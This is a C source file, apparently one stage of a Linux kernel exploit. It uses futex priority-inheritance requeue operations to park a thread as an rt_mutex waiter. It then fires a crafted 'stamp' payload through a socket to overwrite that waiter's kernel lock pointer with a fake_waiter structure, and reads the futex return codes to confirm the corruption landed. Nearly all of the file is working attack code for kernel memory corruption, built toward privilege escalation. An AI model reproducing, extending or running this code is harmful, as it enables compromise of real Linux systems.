/* Decisive test: did the MCAST stamp rewrite the parked waiter?
 *
 * With CONFIG_HW_FUTEX_PI the futex code walks with RT_MUTEX_FULL_CHAINWALK,
 * so rt_mutex_adjust_prio_chain() does NOT exit at the equal-priority check --
 * it sets requeue=false and continues to
 *
 *     lock = waiter->lock;                       // [4]  <-- reads our stamp
 *     if (!raw_spin_trylock(&lock->wait_lock)) ...
 *
 * Therefore, if we overwrite waiter->lock with a *free* rt_mutex we own:
 *   - trylock succeeds,
 *   - lock != orig_lock and rt_mutex_owner(lock) == NULL != top_task,
 *   - the "!rt_mutex_owner(lock)" exit fires and the walk returns 0,
 * so FUTEX_CMP_REQUEUE_PI stops returning -EDEADLK.
 *
 * If the stamp missed, everything is untouched and we still get -EDEADLK.
 * That is an unambiguous discriminator, and it cannot fault: the lock we name
 * is a real object in our own mapping.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>

#include "stamp.h"

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target, *spare;

static void *waiter(void *p)
{
    (void)p;
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    futex6(park, FUTEX_WAIT_REQUEUE_PI, 0, NULL, target, 0);
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2; spare = inner + 3;
    *spare = 0;   /* nobody owns it */

    int fd = stamp_open();
    if (fd < 0) { printf("[sp] no socket\n"); return 1; }

    unsigned prio_off = CAR_MCAST_PRIO_OFF;
    if (argc > 1) prio_off = (unsigned)strtoul(argv[1], NULL, 0);
    printf("[sp] prio_off=%#x  lock_off=%#x\n", prio_off,
           prio_off - (0x50 - 0x38));

    pthread_t w, o;
    pthread_create(&w, NULL, waiter, NULL);
    usleep(40000);
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);
    printf("[sp] parked: park=%u target=%u\n", *park, *target);

    errno = 0;
    long base = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[sp] baseline  requeue=%ld errno=%d (expect -1/35)\n", base, errno);

    /* Stamp ONLY waiter->lock with the free `spare` lock.  prio is left at 0 so
     * the kernel's own value stays in place. */
    uint8_t payload[CAR_MCAST_LEN_SAFE];
    struct fake_waiter fw = { .lock = (uint64_t)(uintptr_t)spare,
                              .task = 0, .prio = 0, .deadline = 0 };
    stamp_build(payload, &fw, prio_off);
    printf("[sp] stamping waiter->lock <- %p\n", (void *)spare);
    int sf = stamp_fire(fd, payload);
    printf("[sp] fired rc=%d errno=%d\n", sf, errno);

    errno = 0;
    long after = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[sp] stamped   requeue=%ld errno=%d\n", after, errno);
    printf("[sp] VERDICT: %s\n",
           after != -1 ? "STAMP LANDED (walk used our lock)"
                       : "no evidence of landing");
    printf("[sp] survived\n");
    return 0;
}
